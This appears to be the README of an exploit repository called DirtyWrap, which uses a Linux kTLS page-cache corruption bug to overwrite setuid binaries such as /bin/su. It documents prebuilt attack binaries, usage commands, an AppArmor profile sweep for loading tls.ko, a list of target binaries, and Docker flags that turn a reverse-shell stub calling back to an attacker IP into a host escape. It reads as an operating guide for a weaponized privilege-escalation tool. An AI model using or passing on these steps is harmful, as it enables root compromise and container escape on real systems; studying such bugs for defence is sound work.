# DirtyWrap

Page-cache corruption via the Linux kTLS software send path (`sk_msg_clone()`
copy-cursor bug). C port of the original `DirtyWrap.py`, plus a container-escape
variant. Static binaries for **x86_64** and **AArch64** are built by GitHub
Actions — see [Releases](../../releases) or the workflow artifacts.

## Files

| File | What it is |
|---|---|
| `DirtyWrap.py` | Original Python proof of concept |
| `DirtyWrap.c` | C port, static binary, arch-aware shellcode |
| `DirtyWrapDocker.c` | Container variant: corrupts a setuid binary and injects a reverse-shell stub |

## Build / downloads

No local build needed: every push builds both architectures via
`.github/workflows/build.yml` and uploads `dirtywrap-x86_64` and
`dirtywrap-aarch64` artifacts. Pushing a `v*` tag also publishes all four
binaries on a GitHub Release.

Local build if wanted:

```sh
gcc -static -O2 -Wall -Wextra -pthread -o DirtyWrap DirtyWrap.c
aarch64-linux-gnu-gcc -static -O2 -Wall -Wextra -pthread -o DirtyWrap-arm64 DirtyWrap.c
# same for DirtyWrapDocker.c
```

## Usage

```sh
./DirtyWrap                     # no args -> /bin/su
./DirtyWrap /path/to/binary     # argv[1] is the file whose page cache to overwrite
./DirtyWrapDocker [target] [attacker_ip] [attacker_port]
```

`DirtyWrapDocker` with no target also defaults to `/bin/su` when it is a
reachable setuid ELF, otherwise auto-discovers and prints every reachable setuid
ELF, tagging each `[HOST]` (bind-mounted from the host) or `[container]` (part
of the image). IP/port can be set with `ATTACKER_IP` / `ATTACKER_PORT`
(default `127.0.0.1:4444`).

Architectures: x86_64 uses `setuid(105)/execve(59)` and
`socket/connect/dup2` syscalls; AArch64 uses `setuid(146)/execve(221)` and
`socket(198)/connect(203)/dup3(24)`. Both stubs were assembled and the embedded
bytes verified byte-for-byte.

## AppArmor mode / automatic profile probing

If `tls.ko` is not loaded, both binaries try to autoload it using the original
trick: create a user+net namespace and add a `bond` interface, which pulls in
`tls` through bonding's module dependency. On Ubuntu, unprivileged userns
creation is denied to most AppArmor profiles, so the code:

1. prints the current profile from `/proc/self/attr/current`;
2. tries profiles named in `DIRTYWRAP_AA_PROFILE` (comma-separated);
3. tries `aa-exec -p rpm ...` (the profile used by the original PoC);
4. tries plain `unshare -Urn ...`;
5. unless `DIRTYWRAP_AA_AUTO=0`, sweeps up to 32 profiles listed in
   `/sys/kernel/security/apparmor/profiles`, stopping as soon as `/sys/module/tls`
   or `/proc/modules` shows `tls` loaded.

This only helps get `tls.ko` loaded — it does not bypass confinement for the
corruption itself, and it cannot help inside a default container where
`unshare` is blocked by seccomp and no `aa-exec` is installed. Run it on the
host side when you control AppArmor policies.

```
DIRTYWRAP_AA_PROFILE=rpm,snapd,lxd ./DirtyWrap /bin/su
DIRTYWRAP_AA_AUTO=0 ./DirtyWrap /bin/su
```

## Does it work with setuid binaries other than `su`?

Yes. Any of these work as the overwritten target:

- `/usr/bin/sudo`, `/usr/bin/passwd`, `/usr/bin/mount`, `/usr/bin/umount`,
  `/usr/bin/pkexec`, `/usr/bin/chfn`, `/usr/bin/chsh`, `/usr/bin/gpasswd`,
  `/usr/bin/newgrp`, `/usr/bin/chage`, `/usr/bin/su`, `/bin/su`, and similar.
- Any root-owned setuid ELF you can `open(O_RDONLY)` — write permission is not
  needed because the corruption happens in the shared page cache.

Conditions:

- It must be an **ELF64** executable (little-endian), not a shell script or a
  symlink to a non-ELF interpreter.
- It must be genuinely setuid-root; otherwise the stub runs with your uid.
- Non-PIE (`ET_EXEC`) binaries are supported: the tool parses the program
  headers and maps `e_entry` (a virtual address) through the containing
  `PT_LOAD` to the correct file offset. The old Python version assumed
  `e_entry == file offset`, which only held for PIE binaries.
- The stub overwrites only up to a page boundary and iterates, so a 168-byte
  AArch64 reverse-shell stub works as well as the 34/52-byte exec stubs.
- IMA/EVM signature enforcement or a vendor-specific integrity check on that
  binary would defeat the modification.

## What is reachable inside a *default* Docker container

Verified against Docker's default seccomp profile and mount behaviour:

- **Allowed:** `splice`, `vmsplice`, `setsockopt`, `socketpair(AF_UNIX)`,
  `socket(AF_INET)`, `send`/`recv`, `pause` — the whole corruption primitive
  works under the default seccomp profile.
- **Blocked:** `unshare` (needs `CAP_SYS_ADMIN`), which the original
  `aa-exec ... unshare -Urn` module-autoload trick relies on. In a default
  container that step silently fails, so **`tls.ko` must already be loaded on
  the host** (common on hosts doing kTLS). `setsockopt(SOL_TCP, TCP_ULP)` then
  fails with `ENOPROTOOPT` if it is not.
- **Default bind mounts:** only `/etc/hosts`, `/etc/hostname`,
  `/etc/resolv.conf`. None are executables, so they are not useful targets.
- **No host root filesystem by default.** The only setuid binaries reachable
  are the image's own. Corrupting those escalates to root *inside the
  container*, not to the host.

For a genuine host escape you must add one of:

```sh
docker run -v /usr/bin/su:/host/usr/bin/su:ro ...        # host setuid binary
docker run -v /:/host:ro ...                             # whole host root
docker run --pid=host ...                                # /proc/1/root is host
```

The reverse-shell callback IP/port must be reachable **from the host**, since
the stub executes in the host's namespace. The corruption is not written to
disk — a cache drop or ordinary eviction restores the original file.

For authorized testing only.
